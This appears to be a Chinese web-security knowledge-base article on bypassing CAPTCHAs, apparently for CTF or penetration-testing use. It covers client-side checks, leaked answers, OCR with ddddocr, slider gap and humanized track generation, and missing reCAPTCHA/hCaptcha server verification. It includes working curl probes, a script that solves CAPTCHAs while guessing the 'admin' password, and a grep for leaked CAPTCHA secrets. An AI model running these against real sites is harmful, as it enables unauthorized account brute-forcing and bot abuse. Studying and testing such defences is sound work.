---
title: 验证码绕过：前端校验、答案泄露、图片识别与滑块行为验证
categories: ["web"]
topics: ["验证码校验侧判定", "答案泄露与可预测 ID", "ddddocr 图片识别", "滑块缺口与轨迹", "第三方 siteverify 缺失"]
signals: ["/captcha 返回图片或 JSON", "gt 与 challenge 参数", "g-recaptcha-response", "h-captcha-response", "localStorage 里的 captcha"]
load_when: 登录/注册/找回密码/发短信接口出现图形验证码、滑块、点选或 reCAPTCHA/hCaptcha，需要自动化提交或判断校验发生在哪一侧时加载
---

# 验证码绕过：前端校验、答案泄露、图片识别与滑块行为验证

> **适用版本**：自研验证码（PHP GD、Java Kaptcha、Python Pillow）+ GeeTest v3/v4、reCAPTCHA v2/v3、hCaptcha
> **最后更新**：2026-12-06
> **覆盖**：校验侧判定、四类服务端缺陷、OCR 流水线、滑块点选、siteverify 缺失
> **边界**：限流并发见 `knowledge/web-api-rate-limit-bypass.md`，OTP 见 `knowledge/web-2fa-bypass.md`
> **参考**：见文末「参考来源」

## 识别与 Triage

**第一信号**：请求体出现 `captcha`、`vcode`、`geetest_validate`、`g-recaptcha-response`、`h-captcha-response`；或页面引了 `gt.js`、`recaptcha/api.js`、`hcaptcha.com/1/api.js`。先分清取码与校验是否两次请求。

```bash
curl -si 'https://T/api/captcha' -b cj.txt -c cj.txt | head -20          # 图片流还是 JSON
for i in 1 2 3; do curl -s 'https://T/api/captcha' | head -c 160; echo; done   # id 是否递增
curl -s 'https://T/api/captcha' | grep -oiE '"(code|answer|text|value)"\s*:\s*"[^"]*"'
curl -s 'https://T/login' | grep -oiE 'data-(code|answer|captcha)[^ >]*'
for d in 'u=a&p=b' 'u=a&p=b&captcha=' 'u=a&p=b&captcha=zzzz'; do          # 缺省/置空/垃圾值
  printf '%-24s' "$d"; curl -s -o /dev/null -w '%{http_code}\n' -X POST 'https://T/api/login' -d "$d"; done
C=ABCD; for i in 1 2 3; do curl -s -X POST 'https://T/api/login' -d "u=a&p=b&captcha=$C" | grep -oiE '失效|invalid' | head -1; done
python3 -c "import base64,sys;p=sys.argv[1].split('.')[0];print(base64.urlsafe_b64decode(p+'='*(-len(p)%4)))" "$SESSION"
```

| 现象 | 推断 |
| --- | --- |
| `/captcha` 返回 JSON 且含 `code`/`answer` | 答案直给，无需 OCR |
| 同一码连提三次都是「验证码错误」 | 首次即失效（正常实现），转 OCR 或找旁路 |
| 第二次起返回「已使用」 | 单次消费且错误也消费 → 爆破不可行 |
| 删掉 `captcha` 仍 200 且进业务 | 服务端根本没校验 |
| `localStorage.captcha` 有值 | 纯前端比对，改存储或删判断即可 |
| 图片 URL 为 `/captcha?id=N` 且 N 递增 | 可遍历历史图片建答案表 |
| 请求带 `geetest_validate` 三字段 | GeeTest，重点看服务端是否二次校验 |
| 有 `g-recaptcha-response` 但填 `test` 仍成功 | siteverify 缺失，任意非空串即可 |

## 核心知识点

### 1. 校验发生在哪一侧：三档判定

| 档位 | 典型实现 | 判定方法 | 利用方式 |
| --- | --- | --- | --- |
| 前端 JS 比对 | 答案在 `data-answer`、`localStorage`、明文 cookie | 断点看比较处；`Object.entries(localStorage)` | 读答案，或删字段让判断短路 |
| 服务端 session 绑定 | `session['captcha']` 比对后 `pop` | 同码连提两次；换 session 提交 | 需 OCR 或找复用/泄露 |
| 独立验证服务 | 引第三方 SDK，后端调 `siteverify` | 看 SDK `<script>` 与隐藏域 | 打服务端校验缺失或 secret 泄露 |

三种前端写法，本质都是答案在客户端：

```js
if (input.value !== window.__CAP__) return false;                  // a) 内联全局变量
if (input.value !== localStorage.getItem('captcha')) return false; // b) 存储
if (input.value !== getCookie('cap_code')) return false;           // c) cookie
```

答案只要到过客户端（`view-source`、`localStorage`、`document.cookie`、`window` 全局变量、`/captcha` 响应体），「人机」就已不成立。

### 2. 四类服务端缺陷的机制

- **无校验**：handler 没读 `captcha` 字段（模板漏接逻辑），或被 `if (config.debug)` 包住。特征是删字段/置空/传 `null` 全部 200。
- **可复用不失效**：通过后没 `session.pop('captcha')`，同一值在 session 生命周期内无限次通过。
- **答案泄露**：`/captcha` 返回 `{"id":"...","code":"8f3a"}`；`<img data-code="8f3a">`；或 session cookie 未加密（Flask 默认只签名）。
- **可预测**：`/captcha?id=1` 递增且图片与 id 一一对应；或答案由 `mt_rand(seed)` 生成且 seed 为秒级时间戳。

关键：**通过后是否销毁**决定能否复用，**失败是否也销毁**决定能否爆破（错误也消费时 1e4 次爆破需 1e4 个 session）。

### 3. 图片识别工程（ddddocr / tesseract）

`ddddocr` 是中文场景命中率最高的通用模型（PyPI 1.6.1，要求 Python ≥3.10；1.5.x 支持更老解释器）：

```python
import ddddocr
ocr = ddddocr.DdddOcr(ocr=True, det=False, show_ad=False)  # det=True 才做目标检测
ocr.set_ranges(0)                        # 收窄字符集，0=纯数字（取值见官方 README）
code = ocr.classification(img_bytes)     # 必须传 bytes，不是路径、不是 PIL.Image
code, prob = ocr.classification(img_bytes, probability=True).values()
ocr.classification(img_bytes, colors=["red", "blue"])   # 彩色字符按颜色分离
```

**透明 PNG**（滑块背景常见）用 `png_fix=True`，否则 alpha 通道干扰识别；**字符集收窄显著提分**，`set_ranges(0)` 后不会把 `0` 认成 `O`；置信度低于 ~0.5 直接重取——错答可能触发风控。

`tesseract` 兜底：`tesseract cap.png stdout --psm 8 -c tessedit_char_whitelist=0123456789`（psm 8 = 单行单词，数字码必须加白名单）。预处理影响大于换模型：二值化（Otsu 或固定 50–60%）、去干扰线（形态学开运算或通道分离）、裁边框。带干扰线的 4 位数字裸模型约 40–70%，预处理后 80%+，重试 3 次可达 95%（**需实测**）。

### 4. 字符集与长度爆破的成本

4 位纯数字 = 1e4；4 位小写 = 4.6e5；6 位小写+数字 = 2.2e9（不可行）。可行性只看两点：是否与 session 绑定、错误是否消费。「一码一 session 且错误即废」成本 = 猜测数 × 取码数，仅 4 位数字量级可行；「一码可多次试」1e4 次以内。吞吐上限由限流决定，见 `knowledge/web-api-rate-limit-bypass.md`。

### 5. 滑块与点选

滑块两类校验：**位置校验**（缺口 x 是否在容差内）与**行为校验**（轨迹、耗时、`w` 加密串）。只做位置校验时算出 x 提交即可；带行为校验的必须模拟轨迹。缺口识别用 OpenCV（灰度 → Canny → `matchTemplate`）或 ddddocr 内置：

```python
det = ddddocr.DdddOcr(det=False, ocr=False, show_ad=False)
r = det.slide_match(target_bytes, background_bytes, simple_target=True)  # {'target': [x1,y1,x2,y2]}
print(r['target'][0])
```

GeeTest v3（`docs.geetest.com/sensebot/apirefer/api/web`）：初始化接口下发 `gt`（站点 id）与 `challenge`（会话随机串）；拖动后 `getValidate()` 返回 `geetest_challenge`/`geetest_validate`/`geetest_seccode`，`bindForm` 注入同名 hidden input。`w` 是「轨迹 + 时间 + 随机数」的加密串（随版本变，**需实测**）。服务端须拿三字段回连二次校验——没做时填非空串即可过。v4 改为直连 `gcaptcha4.geetest.com/validate`，参数 `lot_number`/`captcha_output`/`pass_token`/`gen_time`/`captcha_id`/`sign_token`，`captcha_output` 无法离线伪造。

### 6. reCAPTCHA / hCaptcha 的服务端校验缺失

- **reCAPTCHA**：`POST https://www.google.com/recaptcha/api/siteverify`，参数 `secret` + `response`（可选 `remoteip`），响应含 `success`、`score`（v3）、`hostname`、`error-codes`。常见缺陷是根本没调，或调了只看 `success` 不看 `score`/`action`/`hostname`。
- **hCaptcha**：`POST https://api.hcaptcha.com/siteverify`（form-urlencoded），参数 `secret`（必）、`response`（必，即 `h-captcha-response`）、`remoteip`、`sitekey`。token 单次、默认 120 秒过期；错误码 `already-seen-response`、`expired-input-response`。
- **secret 泄露**：在 `config.js`、`app.*.js` 里搜 `6Lc`（reCAPTCHA 前缀）或 `0x` 开头的 hCaptcha secret。拿到 secret 仍需有效 token，价值在于确认校验是否真存在。
- **最省事的测试**：把 token 改成 `test`、`a`、空串，或复用一次成功过的 token，看业务是否成功。

### 7. 验证码 ≠ OTP

验证码证明「你是人」，OTP 证明「你持有某个因子」。二者常同表单出现但缺陷模型完全不同：OTP 的复用、时间窗、备份码、半认证态见 `knowledge/web-2fa-bypass.md`。若 6 位数字既能当图形码又能当短信码，优先按 OTP 那套（爆破 + 时间窗 + 复用）去打。

## 攻击链与解题流程

### Step 1 — 判定校验侧与字段契约

**目的**：确定答案在哪产生、在哪比对，避免对着图片做无用 OCR。

**命令**：
```bash
for v in '__ABSENT__' '' 'zzzz'; do
  if [ "$v" = "__ABSENT__" ]; then D='u=a&p=b'; else D="u=a&p=b&captcha=$v"; fi
  printf '%-10s ' "$v"; curl -s -X POST https://T/api/login -d "$D" | head -c 120; echo
done
# Console: Object.entries(localStorage); document.cookie
```

**失败分支**：
- 三种都返回同一句「验证码错误」→ 服务端确实校验，进 Step 3。
- 删字段报 500/422 → 字段必填但可能只校验非空，试 `captcha=1`。
- 响应含 `data-code` → 直接读答案，跳 Step 5 收尾。

### Step 2 — 找答案泄露与可预测性

**目的**：不做图像识别就拿到答案，成本最低、成功率最高。

**命令**：
```bash
curl -s https://T/api/captcha | python3 -m json.tool
curl -s https://T/api/captcha | grep -oiE 'data-[a-z-]+="[^"]*"'
for i in $(seq 1 20); do curl -s -o "c_$i.png" -w "%{http_code} " "https://T/captcha?id=$i"; done; echo
```

**失败分支**：
- 纯图片流 → 走 Step 3 OCR。
- id 是 UUID/随机串 → 不可预测，转 OCR 或复用测试。
- session 是加密 cookie → base64 解出乱码，放弃此路。

### Step 3 — 复用语义与 OCR 闭环

**目的**：确定一码能用几次、错误是否消费，再把「取码 → 识别 → 提交」做成闭环。

**命令**：
```bash
for i in 1 2 3 4; do curl -s -X POST https://T/api/login -d "u=a&p=b&captcha=$C" | grep -oiE '错误|失效|invalid' | head -1; done
curl -s -X POST https://T/api/login -H "Cookie: PHPSESSID=other" -d "u=a&p=b&captcha=$C" | head -c 100
pip install ddddocr && python3 cap_solve.py https://T/api/captcha https://T/api/login 20
```

**失败分支**：
- 错误也消费 → 只能一码一猜，成本 = 猜测数 × 取码数，仅 1e4 量级可接受。
- 跨 session 也通过 → 验证码是全局的，建「码→答案」字典反复用。
- 识别率 <30% → 先预处理（二值化/去干扰线/裁边），再试 `colors=` 分离彩色字符。
- 连续错答被锁定 → 降速 + 换 session + 每次错答后重新取码。

### Step 4 — 滑块/点选与第三方挑战

**目的**：通过带轨迹校验的挑战，或证明其校验可被绕过。

**命令**：
```bash
curl -s -X POST https://T/api/slide -d "x=137&track=" | head -c 200   # 只交位置，看是否校验轨迹
python3 slide_gap.py bg.png slice.png
curl -s -X POST https://T/api/login -d 'u=a&p=b&g-recaptcha-response=test' -o /dev/null -w '%{http_code}\n'
curl -s https://T/static/js/main.js | grep -oE '(6Lc[A-Za-z0-9_-]{30,}|0x[A-Za-z0-9]{20,})' | head
```

**失败分支**：
- 只交 x 返回「轨迹异常」→ 必须生成轨迹，并检查是否有 `w` 加密串。
- 有 `w` 参数 → 断点抓生成函数，看是否含时间戳/随机数（每次不同则不能重放）。
- 伪造 token 被拒（`invalid-input-response`）→ 服务端确实校验，转滑块面。

### Step 5 — 收尾验证

**目的**：确认「过了验证码」等于「真的进了业务」，而不是只过了一关 UI。

**命令**：
```bash
curl -s -b cj.txt https://T/api/me | head -c 200                    # 受保护接口是否返回真实数据
curl -s -b cj.txt -X POST https://T/api/password -d 'new=Passw0rd!' -o /dev/null -w '%{http_code}\n'
```

**失败分支**：
- `/api/me` 仍 401 → 只过了 UI，回到 Step 1 重新判定。
- 后续步骤无验证码 → 直接跳步，走业务逻辑/状态机路径。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 纯前端内联比较 | 页面有 `data-answer` 或 `window.__CAP__` | 直接读值，或删字段让 `if` 短路 |
| localStorage/sessionStorage 存答案 | Console 能看到 `captcha` 键 | 改存储值或删判断逻辑 |
| cookie 明文存答案 | `document.cookie` 含 `cap_code=` | 读 cookie；HttpOnly 时改走响应泄露 |
| 服务端完全不校验 | 删字段仍 200 且进业务 | 一次请求确认，无需 OCR |
| 校验通过不销毁 | 同一码连提两次都成功 | 建「码→答案」缓存，一码打穿流程 |
| 响应泄露答案 | `/captcha` JSON 含 `code`/`answer` | 注意字段名变体 `text`/`value`/`result` |
| 图片 ID 可预测 | `/captcha?id=1` 递增且历史图可访问 | 遍历下载 + 离线批量 OCR |
| 算术/中文题验证码 | 图片是 `3+5=?` 或汉字 | 中文题用 ddddocr 默认模型；算术题 OCR 后本地求值 |
| 滑块只校验位置 | 提交 `x=` 直接成功 | 模板匹配算缺口 x，无需轨迹 |
| 滑块带轨迹校验 | 返回「轨迹异常」 | 先快后慢 + 抖动 + 末端回拉，800–2000ms |
| GeeTest v3 未二次校验 | 请求带三字段但随便填能过 | 三字段任意非空串；否则需逆向 `w` |
| GeeTest v4 | 参数含 `lot_number`/`pass_token` | `captcha_output` 无法离线伪造，只能打服务端是否真调 validate |
| reCAPTCHA 服务端缺失 | `g-recaptcha-response=test` 仍成功 | 任意非空串；v3 还要看 `score` 阈值是否被忽略 |
| hCaptcha 服务端缺失 | `h-captcha-response` 任意值通过 | token 单次 + 120s 过期，复用得 `already-seen-response` |
| 音频/无障碍验证码 | 有喇叭图标或 `/audio-captcha` | 音频常是纯数字无干扰线，识别率高于图片 |
| 验证码与手机号绑定错位 | captcha 绑 session，OTP 绑手机号 | 跨 session 复用 captcha，OTP 打受害者号码 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| Python | 3.10+ | 主语言 | ddddocr 1.6.x 要求 ≥3.10 |
| ddddocr | 1.6.1 | 通用 OCR / 滑块匹配 | `pip install ddddocr`，首次运行下载模型 |
| opencv-python | 4.9+ | 缺口匹配、预处理 | `cv2.matchTemplate` + Canny |
| Pillow | 10.x | 二值化、裁边、通道分离 | 与 ddddocr 的 bytes 输入配合 |
| tesseract | 5.x | 命令行 OCR 兜底 | 需系统安装 + tessdata |
| requests | 2.31+ | 会话保持 | 验证码必须与业务同 session |

### 模板 1：OCR 闭环（取码 → 识别 → 提交 → 统计）

```python
#!/usr/bin/env python3
# 用法：python3 cap_solve.py https://T/api/captcha https://T/api/login 30
import sys, requests, ddddocr
cap_url, login_url, n = sys.argv[1], sys.argv[2], int(sys.argv[3])
ocr = ddddocr.DdddOcr(ocr=True, det=False, show_ad=False)
ocr.set_ranges(0)                      # 纯数字；其他字符集按官方 README 选值
s, ok = requests.Session(), 0
for i in range(n):
    img = s.get(cap_url, timeout=10).content
    try:
        code, prob = ocr.classification(img, probability=True).values()
    except Exception as e:
        print(f"[{i:03d}] ocr-error {e}"); continue
    if prob < 0.5:                     # 低置信度不提交，避免触发风控
        print(f"[{i:03d}] skip low-prob {prob:.2f}"); continue
    r = s.post(login_url, timeout=10, data={"username": "admin", "password": f"pw{i}", "captcha": code})
    hit = r.status_code == 200 and "incorrect" not in r.text.lower(); ok += hit
    print(f"[{i:03d}] code={code!r} p={prob:.2f} status={r.status_code} hit={hit}")
print(f"提交 {n} 次，业务命中 {ok} 次")
```

### 模板 2：滑块缺口定位 + 人类化轨迹

```python
#!/usr/bin/env python3
# 用法：python3 slide_gap.py background.png slice.png
import sys, cv2
bg = cv2.imread(sys.argv[1], cv2.IMREAD_GRAYSCALE)
tp = cv2.imread(sys.argv[2], cv2.IMREAD_GRAYSCALE)
res = cv2.matchTemplate(cv2.Canny(bg, 100, 200), cv2.Canny(tp, 100, 200), cv2.TM_CCOEFF_NORMED)
_, score, _, loc = cv2.minMaxLoc(res)
print(f"缺口 x={loc[0]} y={loc[1]} score={score:.4f}")

def track(distance, steps=32):
    """三次缓出曲线 + 末端 2px 回拉"""
    xs, prev = [], 0
    for i in range(1, steps + 1):
        cur = round(distance * (1 - (1 - i / steps) ** 3))
        xs.append(max(1, cur - prev)); prev = cur
    return xs + [-2, 2]

print("轨迹增量:", track(loc[0]))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把「前端跳转成功」当绕过 | 页面进了首页，但接口仍 401 | 绕过后再请求需登录的接口，看是否真拿到数据 |
| 忘了验证码与 session 绑定 | 用 A 会话的码在 B 会话提交，永远失败 | 固定单 session 复现；跨 session 只作绑定维度测试 |
| 把 base64 图片当二进制喂 OCR | `classification` 报解码错误 | 先 `base64.b64decode`，或直接传 `resp.content` |
| 透明 PNG 未处理 alpha | 识别率骤降或全错 | `DdddOcr(png_fix=True)` 或先 `convert('RGB')` |
| 字符集没收窄 | `0`→`O`、`1`→`l` 混淆 | `set_ranges(0)` 后重测同一批图片准确率 |
| 同一码上反复重试 | 第 2 次起全是「已失效」 | 每次提交前重新取码，一码一猜 |
| 滑块轨迹匀速直线 | 位置对但返回「行为异常」 | 换缓出曲线 + 抖动，总时长 >800ms |
| 点选坐标未还原缩放 | 点位整体偏移 | 用 `naturalWidth/clientWidth` 换算后再提交 |
| 只测 v2 不测 v3 | v3 无感，误判「没有验证码」 | 检查页面是否带 `grecaptcha.execute` 与 `action` |
| 忽略 CDN 缓存 | 连续取码拿到同一张图，误判不可预测 | 加 `Cache-Control: no-cache` 或随机 query |
| 把 OTP 当验证码打 | 爆破 6 位短信码触发账号锁定 | 先看字段名与发送接口，OTP 走 `web-2fa-bypass.md` |

## 进阶方向

- **答案空间反推**：同一 id 的图片与答案若固定映射（模板渲染），可离线建全量字典，在线识别降为查表。
- **模型微调**：站点字体固定时抓 200–500 张图标注，用 `import_onnx_path` 换自训练模型，识别率可从 70% 提到 95%+（需实测）。
- **行为指纹对抗**：滑块还看 `mousemove` 加速度分布、`touchstart` 压力、停留时长；Puppeteer 的 `page.mouse` 分步移动比合成事件更真。
- **`w` 参数逆向**：GeeTest 的 `w` 是「轨迹 + 时间 + 随机数」经 AES/RSA 混合加密的串，入口通常在 `gt.js` 的 `$_C`/`$_D`，定位方法见 `web-frontend-js-crypto-reverse.md`。
- **服务端校验审计**：拿到源码时搜 `siteverify`、`recaptcha`、`geetest`，确认是否有「调用但忽略返回值」「只在注册页调用」的实现。

## 参考来源

1. OWASP Automated Threats（OAT-009 CAPTCHA Defeat）— https://owasp.org/www-project-automated-threats-to-web-applications/（访问于 2026-12-06）
2. ddddocr 官方仓库 — https://github.com/sml2h3/ddddocr（访问于 2026-12-06）
3. ddddocr PyPI 记录（1.6.1）— https://pypi.org/project/ddddocr/（访问于 2026-12-06）
4. GeeTest v3 Web 前端 API（getValidate / bindForm）— https://docs.geetest.com/sensebot/apirefer/api/web（访问于 2026-12-06）
5. GeeTest v4 服务端 validate 接口 — https://docs.geetest.com/gt4/deploy/server/node（访问于 2026-12-06）
6. hCaptcha 服务端校验文档（siteverify、错误码）— https://docs.hcaptcha.com/（访问于 2026-12-06）
7. Google reCAPTCHA siteverify 文档 — https://developers.google.com/recaptcha/docs/verify（访问于 2026-12-06）
8. Tesseract 官方文档（psm 模式与参数）— https://tesseract-ocr.github.io/tessdoc/（访问于 2026-12-06）
9. OpenCV 模板匹配教程 — https://docs.opencv.org/4.x/d4/dc6/tutorial_py_template_matching.html（访问于 2026-12-06）
